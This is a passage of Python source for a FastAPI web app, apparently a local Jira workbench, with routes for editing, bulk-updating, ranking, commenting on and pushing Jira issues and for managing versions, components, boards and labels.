        {"".join(sections) or "<p>Nothing to push.</p>"}
        {push_form}
        {PUSH_PENDING_SCRIPT if total else ""}
        """
        return page(body, title="Review changes - Jira Workbench", active_nav="items", form_wrapped=False)

    @app.get("/items/{key}", response_class=HTMLResponse)
    def item_page(key: str, flash: str | None = None, flash_kind: str | None = None) -> str:
        detail = item_detail_data(jira_dir, key)
        if detail is None:
            freshdesk_detail = freshdesk_ticket_detail_data(jira_dir, key)
            if freshdesk_detail is None:
                raise HTTPException(status_code=404, detail=f"work item {key} is not synced locally")
            return render_freshdesk_detail_page(
                jira_dir, config, key, freshdesk_detail, flash=flash, flash_kind=flash_kind
            )
        project = issue_project_key(detail["issue"])
        read_only = is_project_read_only(jira_dir, project)
        shadow = load_shadow(jira_dir, key)
        comment_rows = list_comments(jira_dir, key, shadow)
        return render_item_detail_page(
            jira_dir,
            config,
            key,
            detail,
            comment_rows,
            shadow,
            read_only=read_only,
            flash=flash,
            flash_kind=flash_kind,
        )

    def _redirect_after_edit(key: str, *, flash: str, flash_kind: str = "success", return_to: str = "") -> RedirectResponse:
        # return_to carries the Items *list* page's full current URL
        # (filters/sort/swimlane and all) when a field/status edit came
        # from an inline row widget there -- without it, every edit route
        # below defaults to the single-item Detail page, which is correct
        # when the edit came from Detail itself but wrongly yanks the user
        # off the list into "view mode" after a list-row edit.
        query_string = urlencode({"flash": flash, "flash_kind": flash_kind})
        target = _local_href(return_to) or f"/items/{key}"
        separator = "&" if "?" in target else "?"
        return RedirectResponse(url=f"{target}{separator}{query_string}", status_code=303)

    def _redirect_to_item(key: str, *, flash: str, flash_kind: str = "success") -> RedirectResponse:
        return _redirect_after_edit(key, flash=flash, flash_kind=flash_kind)

    def _require_synced(key: str) -> dict[str, Any]:
        detail = item_detail_data(jira_dir, key)
        if detail is None:
            raise HTTPException(status_code=404, detail=f"work item {key} is not synced locally")
        return detail

    @app.post("/items/{key}/fields", dependencies=[Depends(_require_same_origin)])
    def post_item_field(
        key: str, field: str = Form(...), value: list[str] = Form([]), return_to: str = Form("")  # noqa: B008
    ) -> RedirectResponse:
        detail = _require_synced(key)
        project = issue_project_key(detail["issue"])
        component_field = config.effective_component_field(project)
        raw_value = ",".join(v for v in value if v.strip())
        encoded = encode_edit_value(field, raw_value, component_field=component_field)
        try:
            set_field(jira_dir, key, field, encoded)
        except ShadowError as exc:
            return _redirect_after_edit(key, flash=str(exc), flash_kind="error", return_to=return_to)
        return _redirect_after_edit(key, flash=f"Saved {field}", return_to=return_to)

    @app.post("/items/{key}/status", dependencies=[Depends(_require_same_origin)])
    def post_item_status(
        key: str, status: str = Form(...), resolution: str = Form(""), return_to: str = Form("")
    ) -> RedirectResponse:
        detail = _require_synced(key)
        categories = observed_status_category_map(jira_dir, issue_project_key(detail["issue"]))
        effective_resolution = resolution.strip() if categories.get(status) == "done" else ""
        try:
            set_field(jira_dir, key, "status", status)
            # Always called (not only when a resolution is given) so moving
            # to a non-done status explicitly clears any resolution left
            # over from a previous done-status change instead of letting it
            # linger in the shadow -- a small deliberate improvement over
            # the TUI's own _edit_status, which only calls this when
            # resolution is truthy.
            set_status_change(jira_dir, key, resolution=effective_resolution or None)
        except ShadowError as exc:
            return _redirect_after_edit(key, flash=str(exc), flash_kind="error", return_to=return_to)
        return _redirect_after_edit(key, flash=f"Status changed to {status}", return_to=return_to)

    _BULK_EDIT_FIELDS = {"status", "priority", "assignee", "component", "fixVersions"}

    def _redirect_after_bulk_edit(*, flash: str, flash_kind: str = "success", return_to: str = "") -> RedirectResponse:
        # Same shape as _redirect_after_edit, but there's no single "key"
        # to fall back to when return_to is empty -- a bulk action always
        # originates from the Items list, so that's the sensible home
        # instead of a single item's own Detail page.
        query_string = urlencode({"flash": flash, "flash_kind": flash_kind})
        target = _local_href(return_to) or "/"
        separator = "&" if "?" in target else "?"
        return RedirectResponse(url=f"{target}{separator}{query_string}", status_code=303)

    @app.post("/items/bulk-fields", dependencies=[Depends(_require_same_origin)])
    def post_bulk_fields(
        keys: list[str] = Form([]),
        bulk_field: str = Form(...),
        status_value: str = Form(""),
        resolution: str = Form(""),
        priority_value: str = Form(""),
        assignee_value: str = Form(""),
        component_value: list[str] = Form([]),
        fixversions_value: list[str] = Form([]),
        return_to: str = Form(""),
    ) -> RedirectResponse:
        # Mirrors bulk_edit_label's own per-item try/except + read-only
        # pre-filter (service.py) -- one unsynced/read-only/failing key
        # never aborts the rest of the batch. Unlike bulk_edit_label, this
        # only ever stages a shadow (set_field/set_status_change), the
        # same as every other Items-list field edit -- it does not push to
        # Jira itself; "Review & push" is still the one place that happens.
        # Named "bulk_field", not "field" -- the per-row widgets already
        # use a hidden input literally named "field" (post_item_field), and
        # reusing that name here made a substring search for one match the
        # other (see the regression this caused in tests before this
        # comment existed).
        if bulk_field not in _BULK_EDIT_FIELDS:
            raise HTTPException(status_code=400, detail=f"unsupported bulk field: {bulk_field}")
        if bulk_field == "status":
            selected_values = [status_value] if status_value.strip() else []
        elif bulk_field == "priority":
            selected_values = [priority_value] if priority_value.strip() else []
        elif bulk_field == "assignee":
            selected_values = [assignee_value] if assignee_value.strip() else []
        elif bulk_field == "component":
            selected_values = component_value
        else:
            selected_values = fixversions_value
        if not selected_values:
            return _redirect_after_bulk_edit(flash="Choose a value first", flash_kind="error", return_to=return_to)

        updated = 0
        skipped_read_only = 0
        skipped_unsynced = 0
        failed: list[str] = []
        for key in {raw_key.strip() for raw_key in keys if raw_key.strip()}:
            detail = item_detail_data(jira_dir, key)
            if detail is None:
                skipped_unsynced += 1
                continue
            project = issue_project_key(detail["issue"])
            if is_project_read_only(jira_dir, project):
                skipped_read_only += 1
                continue
            try:
                if bulk_field == "status":
                    categories = observed_status_category_map(jira_dir, project)
                    effective_resolution = resolution.strip() if categories.get(selected_values[0]) == "done" else ""
                    set_field(jira_dir, key, "status", selected_values[0])
                    set_status_change(jira_dir, key, resolution=effective_resolution or None)
                else:
                    component_field = config.effective_component_field(project)
                    actual_field = (component_field or "components") if bulk_field == "component" else bulk_field
                    # A single-select project (a custom component field, or
                    # fix_version_single_select) only ever wants one value --
                    # the same [:1] truncation the Items list's own row
                    # widget applies (see render_items_page) -- extra picks
                    # from a multi-project bulk selection are silently
                    # dropped for that item rather than rejected outright.
                    is_single = (bulk_field == "component" and bool(component_field)) or (
                        bulk_field == "fixVersions" and config.fix_version_single_select_project(project)
                    )
                    values_for_item = selected_values[:1] if is_single else selected_values
                    encoded = encode_edit_value(
                        actual_field, ",".join(values_for_item), component_field=component_field
                    )
                    set_field(jira_dir, key, actual_field, encoded)
                updated += 1
            except ShadowError as exc:
                failed.append(f"{key}: {exc}")

        parts = [f"Updated {updated} item(s)"]
        if skipped_read_only:
            parts.append(f"{skipped_read_only} skipped (read-only project)")
        if skipped_unsynced:
            parts.append(f"{skipped_unsynced} skipped (not synced)")
        if failed:
            parts.append(f"{len(failed)} failed")
        flash_kind = "error" if failed and not updated else "success"
        return _redirect_after_bulk_edit(flash=", ".join(parts), flash_kind=flash_kind, return_to=return_to)

    @app.post("/items/bulk-revert", dependencies=[Depends(_require_same_origin)])
    def post_bulk_revert(keys: list[str] = Form([]), return_to: str = Form("")) -> RedirectResponse:
        # No read-only-project check, unlike post_bulk_fields -- discarding
        # a local shadow never touches Jira, so it's never blocked by that
        # (matches the single-item /items/{key}/revert route).
        reverted = 0
        skipped_unsynced = 0
        for key in {raw_key.strip() for raw_key in keys if raw_key.strip()}:
            if item_detail_data(jira_dir, key) is None:
                skipped_unsynced += 1
                continue
            delete_shadow(jira_dir, key)
            reverted += 1

        parts = [f"Reverted {reverted} item(s)"]
        if skipped_unsynced:
            parts.append(f"{skipped_unsynced} skipped (not synced)")
        return _redirect_after_bulk_edit(flash=", ".join(parts), return_to=return_to)

    @app.post("/items/{key}/board-position", dependencies=[Depends(_require_same_origin)])
    def post_item_board_position(
        key: str,
        board: str = Form(...),
        target_scope: str = Form(...),
        project: str = Form(""),
        before_key: str = Form(""),
        after_key: str = Form(""),
    ) -> dict[str, Any]:
        # Returns JSON, not a redirect -- this is the drag-and-drop handler's
        # own fetch() target (see BOARD_SECTIONS_SCRIPT), the first
        # non-form-POST write route in this app. The scoped "New issue" flow
        # (post_new_issue) calls the same underlying metadata.py functions
        # directly rather than this route, since it already has a live
        # client open from creating the issue.
        # The project comes from the synced issue, never from the form: the
        # move/rank calls act on ``key``, so the read-only guard and board
        # lookup must be evaluated against ``key``'s own project.
        submitted_project = project.strip()
        project = issue_project_key(_require_synced(key)["issue"])
        if submitted_project and submitted_project != project:
            return {"ok": False, "error": f"{key} belongs to project {project}, not {submitted_project}"}
        board_entry = _find_board_entry(jira_dir, project, board)
        if board_entry is None:
            return {"ok": False, "error": f"board {board!r} not found for project {project}"}
        if is_project_read_only(jira_dir, project):
            return {"ok": False, "error": f"project {project} is read-only"}
        board_id = board_entry.get("id")
        current_scope = "backlog" if key in (board_entry.get("backlogKeys") or []) else "active"

        try:
            _, client = api_client_from_config(project, config.jira_url, config.jira_email, config.jira_api_token)
            if target_scope != current_scope:
                if target_scope == "backlog":
                    move_issue_to_backlog(client, board_id, key)
                else:
                    move_issue_to_board(client, board_id, key)
        except Exception as exc:  # noqa: BLE001 -- surfaced to the caller as JSON, not raised
            return {"ok": False, "error": str(exc)}
        try:
            if before_key or after_key:
                rank_field_id = cached_rank_field_id(client)
                if rank_field_id and before_key:
                    rank_issue_before(client, key, before_key, rank_field_id)
                elif rank_field_id:
                    rank_issue_after(client, key, after_key, rank_field_id)
            _patch_board_order(
                jira_dir,
                project,
                board,
                key,
                target_scope=target_scope,
                before_key=before_key or None,
                after_key=after_key or None,
            )
        except Exception as exc:  # noqa: BLE001 -- surfaced to the caller as JSON, not raised
            if target_scope == current_scope:
                return {"ok": False, "error": str(exc)}
            # Jira already moved the issue to the other scope; record that
            # (position unknown, so appended) before reporting the failed
            # rank, or the reload shows it back in its old section.
            scope_label = "backlog" if target_scope == "backlog" else "board"
            try:
                _patch_board_order(jira_dir, project, board, key, target_scope=target_scope, before_key=None)
            except Exception as patch_exc:  # noqa: BLE001
                return {
                    "ok": False,
                    "error": f"{key} was moved to the {scope_label}, but ranking failed: {exc}; "
                    f"updating the local board cache also failed: {patch_exc}",
                }
            return {"ok": False, "error": f"{key} was moved to the {scope_label}, but ranking failed: {exc}"}
        return {"ok": True}

    @app.post("/items/{key}/board-scope", dependencies=[Depends(_require_same_origin)])
    def post_item_board_scope(
        request: Request, key: str, project: str = Form(...), board: str = Form(...),
        target_scope: str = Form(...), return_to: str = Form(""),
    ) -> Response:
        def respond(message: str, *, error: bool = False) -> Response:
            if "application/json" in request.headers.get("accept", ""):
                return JSONResponse(
                    {"ok": False, "error": message} if error
                    else {"ok": True, "scope": target_scope, "message": message}
                )
            return _redirect_after_edit(
                key, flash=message, flash_kind="error" if error else "success", return_to=return_to,
            )

        if target_scope not in _BOARD_SCOPE_LABELS:
            return respond(f"unknown scope {target_scope!r}", error=True)
        actual_project = issue_project_key(_require_synced(key)["issue"])
        if project.strip() and project.strip() != actual_project:
            return respond(f"{key} belongs to project {actual_project}, not {project}", error=True)
        if is_project_read_only(jira_dir, actual_project):
            return respond(f"project {actual_project} is read-only", error=True)
        board_entry = _find_board_entry(jira_dir, actual_project, board)
        current_scope = "backlog" if key in ((board_entry or {}).get("backlogKeys") or []) else "active"
        if board_entry is not None and current_scope == target_scope:
            return respond(f"{key} is already in {_BOARD_SCOPE_LABELS[target_scope]}")
        result = post_item_board_position(key, board, target_scope, actual_project, "", "")
        return respond(
            result.get("error") or f"Moved {key} to {_BOARD_SCOPE_LABELS[target_scope]}",
            error=not result["ok"],
        )

    @app.post("/items/{key}/comments", dependencies=[Depends(_require_same_origin)])
    def post_item_comment(key: str, body: str = Form(...)) -> RedirectResponse:
        _require_synced(key)
        if not body.strip():
            return _redirect_to_item(key, flash="Comment body cannot be empty", flash_kind="error")
        try:
            add_comment(jira_dir, key, body.strip())
        except ShadowError as exc:
            return _redirect_to_item(key, flash=str(exc), flash_kind="error")
        return _redirect_to_item(key, flash="Comment added")

    @app.post("/items/{key}/comments/{comment_id}/edit", dependencies=[Depends(_require_same_origin)])
    def post_item_comment_edit(key: str, comment_id: str, body: str = Form(...)) -> RedirectResponse:
        _require_synced(key)
        try:
            edit_comment(jira_dir, key, comment_id, body)
        except ShadowError as exc:
            return _redirect_to_item(key, flash=str(exc), flash_kind="error")
        return _redirect_to_item(key, flash="Comment updated")

    @app.post("/items/{key}/comments/{comment_id}/delete", dependencies=[Depends(_require_same_origin)])
    def post_item_comment_delete(key: str, comment_id: str) -> RedirectResponse:
        _require_synced(key)
        shadow = load_shadow(jira_dir, key)
        rows = {row["id"]: row for row in list_comments(jira_dir, key, shadow)}
        row = rows.get(comment_id)
        state = row["state"] if row else ("local-new" if is_local_comment_id(comment_id) else "synced")
        try:
            if state == "pending-delete":
                undelete_comment(jira_dir, key, comment_id)
                flash = "Delete undone"
            elif state == "local-new":
                remove_local_comment(jira_dir, key, comment_id)
                flash = "Comment discarded"
            else:
                delete_comment(jira_dir, key, comment_id)
                flash = "Comment queued for deletion"
        except ShadowError as exc:
            return _redirect_to_item(key, flash=str(exc), flash_kind="error")
        return _redirect_to_item(key, flash=flash)

    @app.post("/items/{key}/revert", dependencies=[Depends(_require_same_origin)])
    def post_item_revert(key: str) -> RedirectResponse:
        _require_synced(key)
        delete_shadow(jira_dir, key)
        return _redirect_to_item(key, flash="Local changes reverted")

    @app.post("/items/{key}/push", dependencies=[Depends(_require_same_origin)])
    def post_item_push(key: str) -> RedirectResponse:
        detail = _require_synced(key)
        project = issue_project_key(detail["issue"])
        try:
            _, client = api_client_from_config(project, config.jira_url, config.jira_email, config.jira_api_token)
        except MetadataError as exc:
            return _redirect_to_item(key, flash=str(exc), flash_kind="error")
        component_field = config.effective_component_field(project) or "components"
        # push_shadows([key]), not push_key directly -- a strict superset of
        # safety (still touches only this one key when it has no parent
        # dependency on another unpushed shadow) that the TUI's own
        # action_push doesn't bother with today.
        result = push_shadows(
            jira_dir,
            [key],
            client,
            component_field=component_field,
            index_component_fields=config.component_fields_by_project(),
        )
        if result.failed:
            error = result.errors[0] if result.errors else "push failed"
            return _redirect_to_item(key, flash=error, flash_kind="error")
        if result.blocked:
            return _redirect_to_item(key, flash=f"{key}: push blocked (unmet dependency)", flash_kind="error")
        if result.pushed:
            return _redirect_to_item(key, flash=f"{key}: pushed to Jira")
        return _redirect_to_item(key, flash=f"{key}: nothing to push")

    @app.post("/items/drafts/{key}/discard", dependencies=[Depends(_require_same_origin)])
    def post_discard_draft(key: str, return_to: str = Form("")) -> RedirectResponse:
        try:
            discard_draft(jira_dir, key)
            params = {"flash": f"{key} discarded", "flash_kind": "success"}
        except ShadowError as exc:
            params = {"flash": str(exc), "flash_kind": "error"}
        params["return_to"] = return_to or "/"
        return RedirectResponse(url=f"/items/push-review?{urlencode(params)}", status_code=303)

    @app.post("/items/push-all", dependencies=[Depends(_require_same_origin)])
    def post_push_all_modified(return_to: str = Form("")) -> RedirectResponse:
        # All projects share one Jira connection. Keep one dependency graph
        # across projects so parents are pushed before their children.
        target = _local_href(return_to) or "/"
        separator = "&" if "?" in target else "?"

        def redirect(message: str, kind: str) -> RedirectResponse:
            query_string = urlencode({"flash": message, "flash_kind": kind})
            return RedirectResponse(url=f"{target}{separator}{query_string}", status_code=303)

        keys_by_project: dict[str, list[str]] = {}
        for key in sorted(modified_issue_keys(jira_dir)):
            detail = item_detail_data(jira_dir, key)
            if detail is None:
                continue
            project = issue_project_key(detail["issue"])
            if project:
                keys_by_project.setdefault(project, []).append(key)
        for key in all_draft_keys(jira_dir):
            draft = load_draft(jira_dir, key)
            if draft is not None and draft.get("project"):
                keys_by_project.setdefault(str(draft["project"]), []).append(key)

        for correction in pending_description_corrections(jira_dir):
            keys_by_project.setdefault(correction["project"], []).append(correction["key"])

        if not keys_by_project:
            return redirect("Nothing to push", "success")

        project_for = {key: project for project, keys in keys_by_project.items() for key in keys}
        project = next(iter(keys_by_project))
        try:
            _, client = api_client_from_config(project, config.jira_url, config.jira_email, config.jira_api_token)
        except MetadataError as exc:
            return redirect(str(exc), "error")
        result = push_shadows(
            jira_dir, list(project_for), client,
            component_field_for=lambda key: config.effective_component_field(project_for[key]) or "components",
            index_component_fields=config.component_fields_by_project(),
        )
        pushed, blocked, failed = result.pushed, result.blocked, result.failed
        errors = list(result.errors)

        if failed or errors:
            detail_suffix = f": {errors[0]}" if errors else ""
            return redirect(f"{pushed} pushed, {failed} failed{detail_suffix}", "error")
        if blocked:
            return redirect(f"{pushed} pushed, {blocked} blocked (unmet dependency)", "error")
        return redirect(f"{pushed} pushed to Jira", "success")

    def _configured_projects() -> list[str]:
        # "FRESHDESK" -- the same pseudo-project freshdesk_ticket_fields
        # already assigns every synced ticket, and the same value the
        # Items list's own Project filter already exposes -- lets Meta >
        # Boards (the only section a Freshdesk-scoped local board actually
        # needs) reach a page for it. Versions/Components have no
        # Freshdesk equivalent and just render their existing empty state
        # for it, same as any project Jira's API has no data for.
        projects = [p.key for p in config.resolved_projects()]
        if config.freshdesk_sources:
            projects.append("FRESHDESK")
        return projects

    def _redirect_to_meta_section(
        section: str, project: str, *, flash: str, flash_kind: str = "success", q: str | None = None
    ) -> RedirectResponse:
        params = {"project": project, "flash": flash, "flash_kind": flash_kind}
        if q:
            params["q"] = q
        return RedirectResponse(url=f"/meta/{section}?{urlencode(params)}", status_code=303)

    @app.get("/meta", response_class=HTMLResponse)
    def meta_page() -> str:
        return render_meta_projects_page(_configured_projects())

    @app.get("/meta/versions", response_class=HTMLResponse)
    def meta_versions_page(
        project: str | None = None,
        q: str | None = None,
        show_archived: str | None = None,
        flash: str | None = None,
        flash_kind: str | None = None,
    ) -> str:
        projects = _configured_projects()
        if not project:
            return render_meta_projects_page(projects, section="versions")
        try:
            versions = meta_versions_data(jira_dir, config, project)
        except MetadataError:
            versions = []
        show_archived_on = show_archived == "1"
        if not show_archived_on:
            # Archived versions are the ones you're least likely to still
            # want to act on (rename/release/delete) -- an active project
            # can accumulate dozens of them over time, crowding out the
            # handful of current versions this page is normally opened
            # for. Hidden by default, one checkbox away when you do need
            # to find one. is_archived_version, not the raw flag -- also
            # hides a version literally named "_archived" here, the same
            # local archived-in-all-but-Jira's-own-flag convention every
            # other archived-exclusion in the app already honors.
            versions = [version for version in versions if not is_archived_version(version)]
        filtered = _filter_by_name(versions, q)
        table = _versions_rows(filtered, project) if filtered else ""
        empty_message = "No versions match that filter." if q else "No versions loaded for this project."
        return render_meta_section_page(
            "versions",
            project,
            projects,
            table,
            q,
            empty_message,
            write_forms_html=_add_version_form(project),
            extra_filter_html=f"""
            <label class="checkbox-row" title="Also list versions Jira has archived">
              <input type="checkbox" name="show_archived" value="1" {"checked" if show_archived_on else ""}
                onchange="this.form.submit()"> Show archived versions
            </label>
            """,
            flash=flash,
            flash_kind=flash_kind,
        )

    @app.post("/meta/versions/add", dependencies=[Depends(_require_same_origin)])
    def post_meta_version_add(project: str = Form(...), name: str = Form(...)) -> RedirectResponse:
        try:
            message = add_meta_version(
                jira_dir, name, project, config.jira_url, config.jira_email, config.jira_api_token
            )
            flash_kind = "success"
        except MetadataError as exc:
            message, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("versions", project, flash=message.splitlines()[0], flash_kind=flash_kind)

    @app.post("/meta/versions/rename", dependencies=[Depends(_require_same_origin)])
    def post_meta_version_rename(
        project: str = Form(...), identifier: str = Form(...), new_name: str = Form(...)
    ) -> RedirectResponse:
        try:
            message = rename_meta_version(
                jira_dir, identifier, new_name, project, config.jira_url, config.jira_email, config.jira_api_token
            )
            flash_kind = "success"
        except MetadataError as exc:
            message, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("versions", project, flash=message.splitlines()[0], flash_kind=flash_kind)

    @app.post("/meta/versions/release", dependencies=[Depends(_require_same_origin)])
    def post_meta_version_release(project: str = Form(...), identifier: str = Form(...)) -> RedirectResponse:
        try:
            message = release_meta_version(
                jira_dir, identifier, None, project, config.jira_url, config.jira_email, config.jira_api_token
            )
            flash_kind = "success"
        except MetadataError as exc:
            message, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("versions", project, flash=message.splitlines()[0], flash_kind=flash_kind)

    @app.post("/meta/versions/archive", dependencies=[Depends(_require_same_origin)])
    def post_meta_version_archive(project: str = Form(...), identifier: str = Form(...)) -> RedirectResponse:
        try:
            message = archive_meta_version(
                jira_dir, identifier, project, config.jira_url, config.jira_email, config.jira_api_token
            )
            flash_kind = "success"
        except MetadataError as exc:
            message, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("versions", project, flash=message.splitlines()[0], flash_kind=flash_kind)

    @app.post("/meta/versions/delete", dependencies=[Depends(_require_same_origin)])
    def post_meta_version_delete(project: str = Form(...), identifier: str = Form(...)) -> RedirectResponse:
        try:
            message = delete_meta_version(
                jira_dir, identifier, None, project, config.jira_url, config.jira_email, config.jira_api_token
            )
            flash_kind = "success"
        except MetadataError as exc:
            message, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("versions", project, flash=message.splitlines()[0], flash_kind=flash_kind)

    @app.get("/meta/components", response_class=HTMLResponse)
    def meta_components_page(
        project: str | None = None, q: str | None = None, flash: str | None = None, flash_kind: str | None = None
    ) -> str:
        projects = _configured_projects()
        if not project:
            return render_meta_projects_page(projects, section="components")
        try:
            components = meta_components_data(jira_dir, config, project)
        except MetadataError:
            components = []
        filtered = _filter_by_name(components, q, name_fn=component_name)
        table = _components_rows(filtered, project, archived_component_names(jira_dir, project)) if filtered else ""
        empty_message = "No components match that filter." if q else "No components loaded for this project."
        component_field = config.effective_component_field(project)
        return render_meta_section_page(
            "components",
            project,
            projects,
            table,
            q,
            empty_message,
            write_forms_html=_add_component_form(project, component_field),
            flash=flash,
            flash_kind=flash_kind,
        )

    @app.post("/meta/components/add", dependencies=[Depends(_require_same_origin)])
    def post_meta_component_add(project: str = Form(...), name: str = Form(...)) -> RedirectResponse:
        try:
            message = add_meta_component(
                jira_dir, name, project, config.jira_url, config.jira_email, config.jira_api_token
            )
            flash_kind = "success"
        except MetadataError as exc:
            message, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("components", project, flash=message.splitlines()[0], flash_kind=flash_kind)

    @app.post("/meta/components/add-option", dependencies=[Depends(_require_same_origin)])
    def post_meta_component_field_option_add(
        project: str = Form(...), name: str = Form(...), context_id: str = Form("")
    ) -> RedirectResponse:
        component_field = config.effective_component_field(project)
        try:
            message = add_meta_component_field_option(
                jira_dir,
                name,
                project,
                component_field,
                context_id or None,
                config.jira_url,
                config.jira_email,
                config.jira_api_token,
            )
            flash_kind = "success"
        except MetadataError as exc:
            message, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("components", project, flash=message.splitlines()[0], flash_kind=flash_kind)

    @app.post("/meta/components/archive", dependencies=[Depends(_require_same_origin)])
    def post_meta_component_archive(
        project: str = Form(...), name: str = Form(...), archived: str = Form("1")
    ) -> RedirectResponse:
        # Purely local -- no Jira API call at all (Jira has no archived
        # concept for components), unlike every other /meta/*/archive-style
        # route in this file, which all mutate real Jira state.
        archive_on = archived == "1"
        try:
            set_component_archived(jira_dir, project, name, archive_on)
            message = f"{'Archived' if archive_on else 'Unarchived'} component {name}"
            flash_kind = "success"
        except MetadataError as exc:
            message, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("components", project, flash=message, flash_kind=flash_kind)

    @app.get("/meta/boards", response_class=HTMLResponse)
    def meta_boards_page(
        project: str | None = None, q: str | None = None, flash: str | None = None, flash_kind: str | None = None
    ) -> str:
        projects = _configured_projects()
        if not project:
            return render_meta_projects_page(projects, section="boards")
        try:
            jira_boards = meta_boards_data(jira_dir, config, project)
        except MetadataError:
            jira_boards = []
        # Local boards live in board_settings.json, not the project's Jira boards cache.
        boards = with_board_settings(jira_dir, jira_boards)
        filtered = _filter_by_name(boards, q)
        table = _boards_rows_with_actions(filtered, project) if filtered else ""
        empty_message = "No boards match that filter." if q else "No boards loaded for this project."
        return render_meta_section_page(
            "boards",
            project,
            projects,
            table,
            q,
            empty_message,
            write_forms_html=_add_local_board_form(project),
            flash=flash,
            flash_kind=flash_kind,
        )

    @app.post("/meta/boards/add", dependencies=[Depends(_require_same_origin)])
    def post_meta_board_add(
        project: str = Form(...),
        name: str = Form(...),
        board_project: str = Form(""),
        status: str = Form(""),
        component: str = Form(""),
        assignee: str = Form(""),
        fix_version: str = Form(""),
        pattern: str = Form(""),
    ) -> RedirectResponse:
        raw_filters = {
            "project": board_project,
            "status": status,
            "component": component,
            "assignee": assignee,
            "fixVersion": fix_version,
        }
        field_filters = {
            field: [v.strip() for v in value.split(",") if v.strip()] for field, value in raw_filters.items() if value.strip()
        }
        try:
            add_local_board(jira_dir, name, field_filters, pattern.strip() or None)
            flash, flash_kind = f"created local board {name}", "success"
        except MetadataError as exc:
            flash, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("boards", project, flash=flash, flash_kind=flash_kind)

    @app.post("/meta/boards/delete", dependencies=[Depends(_require_same_origin)])
    def post_meta_board_delete(project: str = Form(...), name: str = Form(...)) -> RedirectResponse:
        try:
            delete_local_board(jira_dir, name)
            flash, flash_kind = f"deleted local board {name}", "success"
        except MetadataError as exc:
            flash, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("boards", project, flash=flash, flash_kind=flash_kind)

    @app.post("/meta/boards/toggle-active", dependencies=[Depends(_require_same_origin)])
    def post_meta_board_toggle_active(
        project: str = Form(...), kind: str = Form(...), identifier: str = Form(...), active: str = Form(...)
    ) -> RedirectResponse:
        try:
            set_board_active(jira_dir, kind, identifier, active == "1")
            verb = "enabled" if active == "1" else "disabled"
            flash, flash_kind = f"{verb} board {identifier}", "success"
        except MetadataError as exc:
            flash, flash_kind = str(exc), "error"
        return _redirect_to_meta_section("boards", project, flash=flash, flash_kind=flash_kind)

    @app.get("/meta/labels", response_class=HTMLResponse)
    def meta_labels_page(
        project: str | None = None, q: str | None = None, flash: str | None = None, flash_kind: str | None = None
    ) -> str:
        projects = _configured_projects()
        if not project:
            return render_meta_projects_page(projects, section="labels")
        component_field = config.effective_component_field(project)
        items = [item for item in load_manifest_items(jira_dir, component_field) if item.get("project") == project]
        counts = label_counts(items)
        filtered = [(label, count) for label, count in counts if not q or q.strip().lower() in label.lower()]
        table = _labels_rows(filtered, project) if filtered else ""
        empty_message = "No labels match that filter." if q else "No labels found for this project."
        note = (
            "<p><em>Jira has no standalone label registry -- apply a new label to an issue "
            "(Detail or New issue page) and it will appear here.</em></p>"
        )
        return render_meta_section_page(
            "labels", project, projects, table, q, empty_message, write_forms_html=note, flash=flash, flash_kind=flash_kind
        )

    @app.post("/meta/labels/rename", dependencies=[Depends(_require_same_origin)])
    def post_meta_label_rename(project: str = Form(...), label: str = Form(...), new_name: str = Form(...)) -> RedirectResponse:
        if not new_name.strip():
            return _redirect_to_meta_section("labels", project, flash="new label name is required", flash_kind="error")
        component_field = config.effective_component_field(project)
        try:
            result = bulk_edit_label(
                jira_dir,
                label,
                new_name.strip(),
                project,
                config.jira_url,
                config.jira_email,
                config.jira_api_token,
                component_field,
                index_component_fields=config.component_fields_by_project(),
            )
        except ShadowError as exc:
            return _redirect_to_meta_section("labels", project, flash=str(exc), flash_kind="error")
        flash, flash_kind = _label_bulk_edit_flash(result, f"renamed '{label}' to '{new_name.strip()}'")
        return _redirect_to_meta_section("labels", project, flash=flash, flash_kind=flash_kind)

    @app.post("/meta/labels/delete", dependencies=[Depends(_require_same_origin)])
    def post_meta_label_delete(project: str = Form(...), label: str = Form(...)) -> RedirectResponse:
        component_field = config.effective_component_field(project)
        try:
            result = bulk_edit_label(
                jira_dir,
                label,
                None,
                project,
                config.jira_url,
                config.jira_email,
                config.jira_api_token,
                component_field,
                index_component_fields=config.component_fields_by_project(),
            )
        except ShadowError as exc:
            return _redirect_to_meta_section("labels", project, flash=str(exc), flash_kind="error")
        flash, flash_kind = _label_bulk_edit_flash(result, f"deleted '{label}'")
        return _redirect_to_meta_section("labels", project, flash=flash, flash_kind=flash_kind)

    @app.get("/roadmap", response_class=HTMLResponse)
    def roadmap_page(
        board: str | None = None, done: str | None = None,
        fixVersion: list[str] | None = Query(None),  # noqa: N803 -- shared filter query name
    ) -> str:
        # Only cached Jira boards carry a rank order (backlogKeys/boardKeys).
        jira_boards = [
            b for b in load_cached_boards(jira_dir) if b.get("kind") == "jira" and b.get("id") is not None and b.get("name")
        ]
        jira_boards.sort(key=lambda entry: (str(entry["name"]).lower(), str(entry["id"])))
        include_done = done == "1"
        selected_versions = list(dict.fromkeys(name.strip() for name in fixVersion or [] if name.strip()))
        if not jira_boards:
            return render_roadmap_page(
                [], None, None, include_done=include_done,
                message="No Jira boards cached yet -- run `jira-wb meta refresh --boards`.",
            )
        requested = board or config.view_board
        board_entry = next((entry for entry in jira_boards if str(entry["id"]) == requested), None)
        if board_entry is None:
            board_entry = next((entry for entry in jira_boards if entry["name"] == requested), jira_boards[0])
        selected = str(board_entry["id"])
        try:
            items = all_items(jira_dir, config)
        except ViewError as exc:
            return render_roadmap_page(jira_boards, selected, None, include_done=include_done, message=str(exc))
        board_items = board_rank_order(items, board_entry)
        version_choices: set[str] = set()
        if any(not item_versions(item) for item in board_items):
            version_choices.add(VIRTUAL_NONE)
        projects = {display_name(item.get("project")) for item in board_items if item.get("project")}
        for project in projects:
            version_choices.update(name for name in version_options(jira_dir, project=project)
                                   if name != VIRTUAL_NONE)
        available = {name.casefold() for name in version_choices}
        eligible_selection = [name for name in selected_versions if name.casefold() in available]
        unavailable_selection = [name for name in selected_versions if name.casefold() not in available]
        warning = None
        if board_entry.get("boardKeys") is None or board_entry.get("backlogKeys") is None:
